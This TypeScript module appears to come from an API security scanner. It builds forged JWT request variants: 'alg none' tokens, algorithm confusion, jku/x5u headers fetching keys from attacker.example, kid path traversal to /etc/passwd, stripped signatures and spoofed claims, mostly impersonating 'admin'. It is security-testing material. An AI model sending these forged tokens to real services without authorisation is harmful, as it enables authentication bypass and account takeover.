import type { ComposeRequest } from '../../model'
import { withoutHeader, withHeader, withPath } from '../../bypass'

export const JWT_SUBMODULE = 'auth::jwt' as const

export type JwtSubmodule =
    | 'auth::jwt.alg-none'
    | 'auth::jwt.rs256-hs256'
    | 'auth::jwt.es256-ps256-hs256'
    | 'auth::jwt.jku-remote-jwks'
    | 'auth::jwt.x5u-remote-cert'
    | 'auth::jwt.kid-path-traversal'
    | 'auth::jwt.kid-known-file'
    | 'auth::jwt.stripped-signature'
    | 'auth::jwt.aud-not-validated'
    | 'auth::jwt.iss-not-validated'
    | 'auth::jwt.exp-nbf-ignored'
    | 'auth::jwt.no-exp'
    | 'auth::jwt.jti-replay'
    | 'auth::jwt.weak-secret'
    | 'auth::jwt.token-in-query-cookie'
    | 'auth::jwt.typ-confusion'
    | 'auth::jwt.nested-jwt'

export const JWT_SUBMODULES: JwtSubmodule[] = [
    'auth::jwt.alg-none',
    'auth::jwt.rs256-hs256',
    'auth::jwt.es256-ps256-hs256',
    'auth::jwt.jku-remote-jwks',
    'auth::jwt.x5u-remote-cert',
    'auth::jwt.kid-path-traversal',
    'auth::jwt.kid-known-file',
    'auth::jwt.stripped-signature',
    'auth::jwt.aud-not-validated',
    'auth::jwt.iss-not-validated',
    'auth::jwt.exp-nbf-ignored',
    'auth::jwt.no-exp',
    'auth::jwt.jti-replay',
    'auth::jwt.weak-secret',
    'auth::jwt.token-in-query-cookie',
    'auth::jwt.typ-confusion',
    'auth::jwt.nested-jwt'
]

import { extractJwt, decodeJwt, encodeJwt, replaceJwt, base64urlEncode } from './tokens'

export function jwtAlgNone(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, alg: 'none' }
            const newToken = encodeJwt(newHeader, decoded.payload, '')
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: none algorithm', newRequest]]
        }
    }
    // No JWT found: synthesize a minimal one
    const noneToken = 'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.'
    return [
        [
            'JWT: none algorithm',
            { ...request, headers: { ...request.headers, authorization: noneToken } }
        ]
    ]
}
const HS256_TOKEN = 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const JKU_TOKEN =
    'Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCIsImprdSI6Imh0dHBzOi8vYXR0YWNrZXIuZXhhbXBsZS9qd2tzLmpzb24ifQ.eyJzdWIiOiJhZG1pbiJ9.signature'
const X5U_TOKEN =
    'Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCIsIng1dSI6Imh0dHBzOi8vYXR0YWNrZXIuZXhhbXBsZS9jZXJ0LnBlbSJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const KID_TRAVERSAL_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uL2V0Yy9wYXNzd2QifQ.eyJzdWIiOiJhZG1pbiJ9.signature'
const KID_KNOWN_FILE_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii9kZXYvbnVsbCJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const STRIPPED_TOKEN = 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.'
const WRONG_AUD_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImF1ZCI6ImF0dGFja2VyIn0.signature'
const WRONG_ISS_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImlzcyI6Imh0dHBzOi8vYXR0YWNrZXIuZXhhbXBsZSJ9.signature'
const EXPIRED_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImV4cCI6MTAwMH0.signature'
const NO_EXP_TOKEN = 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const JTI_REPLAY_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImp0aSI6InJlcGxheWVkLWp0aSJ9.signature'
const WEAK_SECRET_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk'
const TYP_CONFUSION_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const NESTED_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsIm5lc3RlZCI6ImV5SmhiR2NpT2lKSVV6STFOaUlzSW5SNWNDSTZJa3BYVkNKOS5leUp6ZFdJaU9pSmhkbUZpYmlJc0ltcDBhU0k2SW1WNFlXMXdiR1VpTENKbGJXRnBiQ0k2SW1WdFlXbHNhV05oZEdsdmJpSjkuIn0.signature'

export function jwtVariants(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    const noneToken = 'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.'
    return [
        ['JWT: none algorithm', withHeader(request, 'authorization', noneToken)],
        ['JWT: path traversal', withPath(request, `/${base.replace(/^\/+/, '')}/..%2fadmin`)]
    ]
}

export function categorizedJwtVariants(
    request: ComposeRequest,
    module: 'auth::jwt' | JwtSubmodule,
    enabledTests: Set<string>
): [string, ComposeRequest][] {
    const variants: [string, ComposeRequest][] = []
    const add = (label: string, next: ComposeRequest) => variants.push([label, next])

    const is = (sub: JwtSubmodule) => module === 'auth::jwt' || module === sub
    const allEnabled = module === 'auth::jwt'
    const check = (sub: JwtSubmodule) => allEnabled || enabledTests.has(sub)

    if (is('auth::jwt.alg-none') && check('auth::jwt.alg-none'))
        for (const v of jwtAlgNone(request)) variants.push(v)
    if (is('auth::jwt.rs256-hs256') && check('auth::jwt.rs256-hs256'))
        for (const v of jwtRs256Hs256(request)) variants.push(v)
    if (is('auth::jwt.es256-ps256-hs256') && check('auth::jwt.es256-ps256-hs256'))
        for (const v of jwtEs256Ps256Hs256(request)) variants.push(v)
    if (is('auth::jwt.jku-remote-jwks') && check('auth::jwt.jku-remote-jwks'))
        for (const v of jwtJkuRemoteJwks(request)) variants.push(v)
    if (is('auth::jwt.x5u-remote-cert') && check('auth::jwt.x5u-remote-cert'))
        for (const v of jwtX5uRemoteCert(request)) variants.push(v)
    if (is('auth::jwt.kid-path-traversal') && check('auth::jwt.kid-path-traversal'))
        for (const v of jwtKidPathTraversal(request)) variants.push(v)
    if (is('auth::jwt.kid-known-file') && check('auth::jwt.kid-known-file'))
        for (const v of jwtKidKnownFile(request)) variants.push(v)
    if (is('auth::jwt.stripped-signature') && check('auth::jwt.stripped-signature'))
        for (const v of jwtStrippedSignature(request)) variants.push(v)
    if (is('auth::jwt.aud-not-validated') && check('auth::jwt.aud-not-validated'))
        for (const v of jwtAudNotValidated(request)) variants.push(v)
    if (is('auth::jwt.iss-not-validated') && check('auth::jwt.iss-not-validated'))
        for (const v of jwtIssNotValidated(request)) variants.push(v)
    if (is('auth::jwt.exp-nbf-ignored') && check('auth::jwt.exp-nbf-ignored'))
        for (const v of jwtExpNbfIgnored(request)) variants.push(v)
    if (is('auth::jwt.no-exp') && check('auth::jwt.no-exp'))
        for (const v of jwtNoExp(request)) variants.push(v)
    if (is('auth::jwt.jti-replay') && check('auth::jwt.jti-replay'))
        for (const v of jwtJtiReplay(request)) variants.push(v)
    if (is('auth::jwt.weak-secret') && check('auth::jwt.weak-secret'))
        for (const v of jwtWeakSecret(request)) variants.push(v)
    if (is('auth::jwt.token-in-query-cookie') && check('auth::jwt.token-in-query-cookie')) {
        add('JWT: token in query', {
            ...request,
            url: `${request.url}?token=${NO_EXP_TOKEN.replace('Bearer ', '')}`
        })
        add(
            'JWT: token in cookie',
            withHeader(request, 'cookie', `token=${NO_EXP_TOKEN.replace('Bearer ', '')}`)
        )
    }
    if (is('auth::jwt.token-in-query-cookie') && check('auth::jwt.token-in-query-cookie'))
        for (const v of jwtTokenInQueryCookie(request)) variants.push(v)
    if (is('auth::jwt.typ-confusion') && check('auth::jwt.typ-confusion'))
        for (const v of jwtTypConfusion(request)) variants.push(v)
    if (is('auth::jwt.nested-jwt') && check('auth::jwt.nested-jwt'))
        for (const v of jwtNestedJwt(request)) variants.push(v)

    return variants
}

export function jwtRs256Hs256(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, alg: 'HS256' }
            const newToken = `${base64urlEncode(JSON.stringify(newHeader))}.${base64urlEncode(JSON.stringify(decoded.payload))}.PLACEHOLDER`
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: RS256->HS256', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.PLACEHOLDER`
    return [
        [
            'JWT: RS256->HS256',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtEs256Ps256Hs256(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, alg: 'HS256' }
            const newToken = `${base64urlEncode(JSON.stringify(newHeader))}.${base64urlEncode(JSON.stringify(decoded.payload))}.PLACEHOLDER`
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: ES256/PS256->HS256', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.PLACEHOLDER`
    return [
        [
            'JWT: ES256/PS256->HS256',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtJkuRemoteJwks(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, jku: 'https://attacker.example/jwks.json' }
            const newToken = encodeJwt(newHeader, decoded.payload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: jku remote JWKS', newRequest]]
        }
    }
    const h = base64urlEncode(
        JSON.stringify({ alg: 'RS256', typ: 'JWT', jku: 'https://attacker.example/jwks.json' })
    )
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: jku remote JWKS',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtX5uRemoteCert(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, x5u: 'https://attacker.example/cert.pem' }
            const newToken = encodeJwt(newHeader, decoded.payload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: x5u remote cert', newRequest]]
        }
    }
    const h = base64urlEncode(
        JSON.stringify({ alg: 'RS256', typ: 'JWT', x5u: 'https://attacker.example/cert.pem' })
    )
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: x5u remote cert',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtKidPathTraversal(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, kid: '../../../../etc/passwd' }
            const newToken = encodeJwt(newHeader, decoded.payload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: kid path traversal', newRequest]]
        }
    }
    const h = base64urlEncode(
        JSON.stringify({ alg: 'HS256', typ: 'JWT', kid: '../../../../etc/passwd' })
    )
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: kid path traversal',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtKidKnownFile(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, kid: '/dev/null' }
            const newToken = encodeJwt(newHeader, decoded.payload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: kid known file', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT', kid: '/dev/null' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: kid known file',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtStrippedSignature(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const parts = token.split('.')
        if (parts.length === 3) {
            const newToken = `${parts[0]}.${parts[1]}.`
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: stripped signature', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.`
    return [
        [
            'JWT: stripped signature',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtAudNotValidated(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newPayload = { ...decoded.payload, aud: 'attacker' }
            const newToken = encodeJwt(decoded.header, newPayload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: aud not validated', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin', aud: 'attacker' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: aud not validated',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtIssNotValidated(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newPayload = { ...decoded.payload, iss: 'https://attacker.example' }
            const newToken = encodeJwt(decoded.header, newPayload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: iss not validated', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin', iss: 'https://attacker.example' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: iss not validated',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtExpNbfIgnored(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newPayload = { ...decoded.payload, exp: 1000, nbf: 9999999999 }
            const newToken = encodeJwt(decoded.header, newPayload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: exp/nbf ignored', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin', exp: 1000, nbf: 9999999999 }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: exp/nbf ignored',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtNoExp(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const { exp, ...rest } = decoded.payload
            const newToken = encodeJwt(decoded.header, rest, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: no exp', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        ['JWT: no exp', { ...request, headers: { ...request.headers, authorization: synthetic } }]
    ]
}

export function jwtJtiReplay(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const jti = decoded.payload.jti || 'replayed-jti'
            const newPayload = { ...decoded.payload, jti }
            const newToken = encodeJwt(decoded.header, newPayload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: jti replay', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin', jti: 'replayed-jti' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: jti replay',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtWeakSecret(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, alg: 'HS256' }
            const newToken = `${base64urlEncode(JSON.stringify(newHeader))}.${base64urlEncode(JSON.stringify(decoded.payload))}.dummysig`
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: weak secret', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.dummysig`
    return [
        [
            'JWT: weak secret',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtTokenInQueryCookie(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const url = new URL(request.url)
        url.searchParams.set('token', token)
        const queryReq = { ...request, url: url.toString() }
        const cookieReq = { ...request, headers: { ...request.headers, cookie: `token=${token}` } }
        return [
            ['JWT: token in query', queryReq],
            ['JWT: token in cookie', cookieReq]
        ]
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `${h}.${p}.sig`
    const url = new URL(request.url)
    url.searchParams.set('token', synthetic)
    return [
        ['JWT: token in query', { ...request, url: url.toString() }],
        [
            'JWT: token in cookie',
            { ...request, headers: { ...request.headers, cookie: `token=${synthetic}` } }
        ]
    ]
}

export function jwtTypConfusion(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, typ: 'JWE' }
            const newToken = encodeJwt(newHeader, decoded.payload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: typ confusion', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWE' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: typ confusion',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}

export function jwtNestedJwt(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const innerToken = encodeJwt(decoded.header, decoded.payload, decoded.signature)
            const newPayload = { ...decoded.payload, nested: innerToken }
            const newToken = encodeJwt(decoded.header, newPayload, decoded.signature)
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: nested JWT', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(
        JSON.stringify({ sub: 'admin', nested: 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiJ9.sig' })
    )
    const synthetic = `Bearer ${h}.${p}.sig`
    return [
        [
            'JWT: nested JWT',
            { ...request, headers: { ...request.headers, authorization: synthetic } }
        ]
    ]
}
